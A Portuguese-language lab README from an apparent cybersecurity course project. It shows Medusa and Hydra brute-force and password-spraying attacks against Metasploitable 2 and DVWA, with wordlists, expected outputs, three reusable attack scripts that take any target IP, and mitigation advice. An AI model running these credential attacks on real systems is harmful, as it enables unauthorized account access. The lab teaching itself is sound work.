# Laboratório de Força Bruta com Kali Linux e Medusa

## 📋 Descrição do Projeto

Este repositório documenta a implementação de um laboratório isolado utilizando **Kali Linux** e a ferramenta **Medusa** para simular ataques de força bruta contra ambientes vulneráveis (**Metasploitable 2** e **DVWA**). O objetivo é compreender técnicas de auditoria de segurança, documentar processos técnicos e propor medidas de mitigação.

> ⚠️ **Aviso**: Todas as atividades foram realizadas em ambiente controlado e autorizado, com fins exclusivamente educacionais.

---

## 🖥️ Ambiente do Laboratório

| Componente | Função | IP |
|---|---|---|
| Kali Linux | Máquina atacante | 192.168.56.101 |
| Metasploitable 2 | Máquina alvo | 192.168.56.102 |
| DVWA | Aplicação web vulnerável | 192.168.56.102/dvwa |

**Configuração de rede**: VirtualBox com rede **Host-Only**, garantindo isolamento total do tráfego.

### Instalação das ferramentas

```bash
sudo apt update && sudo apt install medusa nmap enum4linux smbclient hydra -y
```

---

## 📁 Estrutura do Repositório

```text
├── README.md
├── wordlists/
│   ├── senhas.txt
│   ├── smb_users.txt
│   └── senhas_spray.txt
├── scripts/
│   ├── ftp_bruteforce.sh
│   ├── smb_spray.sh
│   └── dvwa_bruteforce.sh
└── images/
    └── README.txt
```

---

## 🎯 Cenário 1: Força Bruta em FTP

### Enumeração

```bash
nmap -sV -p 21 192.168.56.102
```

**Saída esperada**:
```text
21/tcp open  ftp     vsftpd 2.3.4
```

### Wordlist utilizada (`wordlists/senhas.txt`)

```text
123456
password
msfadmin
admin
root
toor
```

### Ataque

```bash
medusa -h 192.168.56.102 -u msfadmin -P wordlists/senhas.txt -M ftp
```

**Saída esperada**:
```text
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

### Validação

```bash
ftp 192.168.56.102
# Informar msfadmin / msfadmin
```

---

## 🌐 Cenário 2: Força Bruta em Formulário Web (DVWA)

### Pré-requisitos

- DVWA configurado no nível **Low**
- URL: `http://192.168.56.102/dvwa/login.php`

### Ataque com Medusa (módulo FORM)

```bash
medusa -h 192.168.56.102 -u admin -P /usr/share/wordlists/rockyou.txt \
  -M http -m FORM:/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed
```

### Alternativa com Hydra

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt 192.168.56.102 http-post-form \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
```

**Saída esperada**:
```text
[80][http-post-form] host: 192.168.56.102   login: admin   password: password
```

---

## 🔐 Cenário 3: Password Spraying em SMB + Enumeração de Usuários

### Enumeração de usuários

```bash
enum4linux -a 192.168.56.102 | tee enum_output.txt
```

**Usuários identificados**: `msfadmin`, `service`, `user`, `postgres`

### Wordlists (`wordlists/smb_users.txt` e `wordlists/senhas_spray.txt`)

**smb_users.txt**:
```text
msfadmin
service
user
postgres
```

**senhas_spray.txt**:
```text
msfadmin
password
123456
postgres
```

### Ataque (Password Spraying)

```bash
medusa -h 192.168.56.102 -U wordlists/smb_users.txt -P wordlists/senhas_spray.txt -M smbnt -t 2
```

**Saída esperada**:
```text
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

### Validação

```bash
smbclient -L //192.168.56.102 -U msfadmin
```

---

## 📜 Scripts do Projeto

### `scripts/ftp_bruteforce.sh`

```bash
#!/bin/bash
# Script de força bruta FTP com Medusa
# Uso: ./ftp_bruteforce.sh <IP_ALVO>

TARGET=$1

if [ -z "$TARGET" ]; then
    echo "Uso: $0 <IP_ALVO>"
    exit 1
fi

echo "[*] Iniciando força bruta FTP contra $TARGET..."
medusa -h $TARGET -u msfadmin -P wordlists/senhas.txt -M ftp

echo "[*] Ataque concluído."
```

### `scripts/smb_spray.sh`

```bash
#!/bin/bash
# Script de password spraying SMB com Medusa
# Uso: ./smb_spray.sh <IP_ALVO>

TARGET=$1

if [ -z "$TARGET" ]; then
    echo "Uso: $0 <IP_ALVO>"
    exit 1
fi

echo "[*] Iniciando password spraying SMB contra $TARGET..."
medusa -h $TARGET -U wordlists/smb_users.txt -P wordlists/senhas_spray.txt -M smbnt -t 2

echo "[*] Ataque concluído."
```

### `scripts/dvwa_bruteforce.sh`

```bash
#!/bin/bash
# Script de força bruta em formulário web DVWA
# Uso: ./dvwa_bruteforce.sh <IP_ALVO>

TARGET=$1

if [ -z "$TARGET" ]; then
    echo "Uso: $0 <IP_ALVO>"
    exit 1
fi

echo "[*] Iniciando força bruta no DVWA em $TARGET..."
medusa -h $TARGET -u admin -P /usr/share/wordlists/rockyou.txt \
  -M http -m FORM:/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed

echo "[*] Ataque concluído."
```

---

## 🔍 Vulnerabilidades Identificadas

| Serviço | Vulnerabilidade | Severidade | Causa |
|---|---|---|---|
| FTP | Credenciais padrão/fracas | 🔴 Alta | `msfadmin:msfadmin` não alterada |
| Web (DVWA) | Ausência de rate limiting/CAPTCHA | 🟡 Média | Nível Low permite tentativas ilimitadas |
| SMB | Senhas fracas + usuários enumeráveis | 🔴 Alta | Contas padrão ativas; enum4linux obtém lista de usuários |

---

## 🛡️ Recomendações de Mitigação

### Política de Senhas
- Exigir mínimo de 12 caracteres, com maiúsculas, minúsculas, números e símbolos
- Desabilitar ou alterar todas as contas padrão (ex.: `msfadmin`)
- Rotação periódica de senhas e proibição de reutilização

### Controle de Login
- Implementar bloqueio de conta após 3–5 tentativas falhas
- Adicionar CAPTCHA ou rate limiting em formulários web
- Restringir acesso a SMB/FTP por ACL/firewall (apenas IPs confiáveis)

### Protocolos e Configuração
- Substituir FTP por SFTP/FTPS
- Desabilitar SMBv1 e habilitar SMB signing/encryption
- Implantar MFA em todos os serviços expostos

### Monitoramento e Detecção
- Monitorar logs de autenticação para múltiplas falhas do mesmo IP em curto intervalo
- Alertar sobre logins em horários atípicos ou origens suspeitas

---

## 📚 Aprendizados

1. **Força bruta é uma questão de custo**: atacantes automatizam milhares de tentativas; a defesa deve elevar o custo com bloqueio e senhas fortes
2. **Enumeração precede o ataque**: no SMB, `enum4linux` obteve usuários válidos antes do spraying, aumentando a taxa de sucesso
3. **Credenciais padrão são o maior risco**: `msfadmin:msfadmin` foi explorada nos três cenários; em ambientes reais, deve ser alterada imediatamente
4. **A ferramenta depende do alvo**: Medusa é eficaz em serviços de rede (FTP/SMB); para formulários web, Hydra ou scripts Python oferecem mais flexibilidade

---

## 📖 Referências

- [Medusa – Documentação Oficial](https://www.kali.org/tools/medusa/)
- [Metasploitable 2 – Documentação](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [MITRE ATT&CK – Brute Force](https://attack.mitre.org/techniques/T1110/)
- [Nmap – Manual Oficial](https://nmap.org/book/man.html)

---

## 👤 Autor

**Icaro304**
- GitHub: [@Icaro304](https://github.com/Icaro304)

---

> Projeto desenvolvido como parte do desafio da DIO – Formação Cybersecurity.
